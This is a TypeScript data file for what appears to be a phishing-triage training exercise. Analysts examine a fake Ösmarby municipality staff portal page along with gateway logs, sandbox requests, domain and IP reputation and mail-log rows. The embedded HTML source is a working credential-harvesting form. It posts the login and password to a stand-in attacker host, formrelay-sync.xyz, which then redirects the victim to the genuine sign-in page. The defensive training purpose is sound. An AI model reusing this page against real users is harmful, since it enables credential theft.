import type { PhishCase } from "../types";

const PAGE = "http://203.0.113.55/osmarby/personal/login.php?u=e.sjoberg%40osmarby.se&ref=roster";
const ACTION = "http://formrelay-sync.xyz/collect.php?src=osm";
const RESET = "http://203.0.113.55/osmarby/personal/reset.php";
const PRIVACY = "http://203.0.113.55/osmarby/personal/privacy.html";

export const case_: PhishCase = {
  id: "staff-portal-login",
  title: "Staff portal page",
  channel: "web",
  level: "beginner",
  company: "medcore",
  org: { name: "Ösmarby kommun", sector: "Municipality", country: "Sweden", size: "about 5,500 staff", mailPlatform: "Exchange Server 2019 on premises behind a Postfix and rspamd gateway", domain: "osmarby.se" },
  brief:
    "Check Point raised an alert at 09:15 for e.sjoberg (Home Care Nurse) on WS-HC-033. The page she opened was captured in the analysis browser. " +
    "Review it, decide what happened, flag what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: false,
    tabTitle: "Sign in | Ösmarby Staff Portal",
    favicon: "Ö",
    theme: { page: "#eef4f3", text: "#1f2937", font: "sans" },
    arrivedFrom:
      "Check Point gateway GW-OSM-01 log: URL Filtering blade, rule 'Staff web access', action Accept, category Uncategorized: e.sjoberg on WS-HC-033 (10.42.16.33) opened this page at 09:14, " +
      "referred from the municipal web mail (Outlook on the web). At 09:15 the custom rule 'Credentials over HTTP' (severity High, action Detect) logged an HTTP POST with a password field from the same host to formrelay-sync.xyz.",
    body: [
      { t: "logo", spot: "s2", brand: "Ösmarby", color: "#1d4e89", sub: "Staff Portal" },
      { t: "p", inl: [{ t: "spot", spot: "s14", text: "Sign in with your Ösmarby account", bold: true }] },
      { t: "banner", spot: "s3", tone: "info", text: "Your session has expired. Please sign in again to open the shared document." },
      { t: "h", inl: [{ t: "spot", spot: "s4", text: "Sign in" }] },
      { t: "p", inl: [{ t: "spot", spot: "s5", text: "December home-care rota (Norra district) was shared with you by the Scheduling Office." }] },
      {
        t: "form", spot: "s7", action: ACTION, submit: "Sign in", submitColor: "#1d4e89",
        fields: [
          { label: "Email address", type: "email", value: "e.sjoberg@osmarby.se", spot: "s8" },
          { label: "Password", type: "password", spot: "s9" },
        ],
      },
      { t: "p", inl: [{ t: "link", spot: "s10", text: "Forgot your password?", href: RESET }] },
      { t: "small", inl: [{ t: "spot", spot: "s11", text: "For help, contact the ICT Service Desk on ext. 4100." }] },
      { t: "hr" },
      { t: "small", inl: [
        { t: "spot", spot: "s12", text: "© 2025 Ösmarby kommun" },
        " ",
        { t: "link", spot: "s13", text: "Privacy", href: PRIVACY },
      ] },
    ],
    source: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in | Ösmarby Staff Portal</title>
<link rel="stylesheet" href="assets/portal.css">
<link rel="icon" href="assets/favicon.png">
</head>
<body>
<div class="card">
  <img src="assets/osmarby-logo.svg" alt="Ösmarby Staff Portal" class="logo">
  <p class="tenant">Sign in with your Ösmarby account</p>
  <div class="notice">Your session has expired. Please sign in again to open the shared document.</div>
  <h1>Sign in</h1>
  <p>December home-care rota (Norra district) was shared with you by the Scheduling Office.</p>
  <form method="POST" action="http://formrelay-sync.xyz/collect.php?src=osm" id="f">
    <label>Email address</label>
    <input type="email" name="login" value="e.sjoberg@osmarby.se">
    <label>Password</label>
    <input type="password" name="passwd" autocomplete="off">
    <input type="hidden" name="ua" id="ua">
    <input type="hidden" name="ref" value="roster">
    <button type="submit">Sign in</button>
  </form>
  <p><a href="reset.php">Forgot your password?</a></p>
  <p class="small">For help, contact the ICT Service Desk on ext. 4100.</p>
  <hr>
  <p class="small">&copy; 2025 Ösmarby kommun <a href="privacy.html">Privacy</a></p>
</div>
<script>
  document.getElementById('ua').value = navigator.userAgent;
</script>
</body>
</html>`,
  },
  tools: {
    urls: [
      {
        url: PAGE,
        finalUrl: PAGE,
        finalTitle: "Sign in | Ösmarby Staff Portal",
        httpRequests: [
          { method: "GET", url: PAGE, status: 200, note: "text/html, 2.4 KB, Server: nginx/1.18.0 (Ubuntu), no TLS" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/portal.css", status: 200, note: "text/css, 4.0 KB" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/osmarby-logo.svg", status: 200, note: "image/svg+xml, 3.1 KB" },
          { method: "GET", url: "http://203.0.113.55/osmarby/personal/assets/favicon.png", status: 200, note: "image/png, 1.1 KB" },
        ],
        formAction: ACTION,
        screenshotNote: "A sign-in card with a dark blue Ösmarby logo and the words 'Staff Portal', served over plain HTTP from the IP address 203.0.113.55. The email box holds e.sjoberg@osmarby.se; the password box is empty. The address bar shows 'Not secure'.",
      },
      {
        url: ACTION,
        redirects: [
          { url: ACTION, status: 302 },
          { url: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", status: 200 },
        ],
        finalUrl: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0",
        finalTitle: "Sign In | Ösmarby Staff Portal",
        httpRequests: [
          { method: "POST", url: ACTION, status: 302, note: "Sandbox test values login=test@example.org, passwd=Test1234; Location: https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0" },
          { method: "GET", url: "https://sts.osmarby.se/adfs/ls/?wa=wsignin1.0", status: 200, note: "text/html, 19 KB; valid certificate for sts.osmarby.se" },
        ],
        screenshotNote:
          "After the POST the browser is redirected to the municipality's real staff sign-in on sts.osmarby.se: the same dark blue logo, an empty username box and a password box. No message about the first form is shown.",
      },
      {
        url: RESET,
        finalUrl: RESET,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: RESET, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
      {
        url: PRIVACY,
        finalUrl: PRIVACY,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: PRIVACY, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
    ],
    domains: [
      {
        domain: "formrelay-sync.xyz",
        registered: "2026-12-03",
        registrar: "NameCheap, Inc.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["dns1.registrar-servers.com", "dns2.registrar-servers.com"],
        a: ["203.0.113.56"],
        asn: "AS64514 (Strovia Cloud SRL, RO)",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "Newly registered, receives cross-site form posts" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "Receives cross-site form posts with login and passwd fields from pages on other hosts" },
          { engine: "Bastion", verdict: "unrated" },
        ],
        categories: ["Newly registered domain"],
        firstSeen: "2026-12-04",
      },
      {
        domain: "osmarby.se",
        registered: "1998-11-02",
        registrar: "Internetstiftelsen registrar member",
        registrant: "Ösmarby kommun",
        nameServers: ["ns1.osmarby.se", "ns2.osmarby.se"],
        mx: ["10 mx1.osmarby.se", "20 mx2.osmarby.se"],
        spf: "v=spf1 mx -all",
        dmarc: "v=DMARC1; p=quarantine; pct=100; rua=mailto:dmarc@osmarby.se",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Government"],
      },
    ],
    ips: [
      {
        ip: "203.0.113.55",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        rdns: "vps55.strovia-cloud.net",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "Serves sign-in pages for several organisations under /<name>/personal/" },
          { engine: "Vigilo", verdict: "suspicious" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.56",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "A record of formrelay-sync.xyz since 2026-12-03" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
    mailboxSearch: {
      tz: "CET (UTC+1)",
      rows: [
        { spot: "e1", time: "2026-12-08 09:02:41", recipient: "e.sjoberg@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796630561.Lw4Qe8Nd2Xc7@orbimail.io>" },
        { spot: "e2", time: "2026-12-08 09:02:43", recipient: "j.holmqvist@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796630563.Fz1Tb6Kp9Vr3@orbimail.io>" },
        { time: "2026-12-08 09:02:44", recipient: "s.nyberg@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Junk", messageId: "<pm.1796630564.Hc8Ym2Ws5Ja0@orbimail.io>" },
        { time: "2026-12-08 09:02:46", recipient: "k.ostlund@osmarby.se", sender: "schema.planering@orbimail.io", subject: "December rota (Norra) shared with you", status: "Delivered", messageId: "<pm.1796630566.Pd3Rn7Gv1Ue9@orbimail.io>" },
        { spot: "e3", time: "2026-12-07 15:30:12", recipient: "hemtjanst-norra@osmarby.se", sender: "schema@osmarby.se", subject: "Rota changes week 50", status: "Delivered", messageId: "<4c91d0e2a7b3@EXCH01.osmarby.local>" },
      ],
    },
  },
};
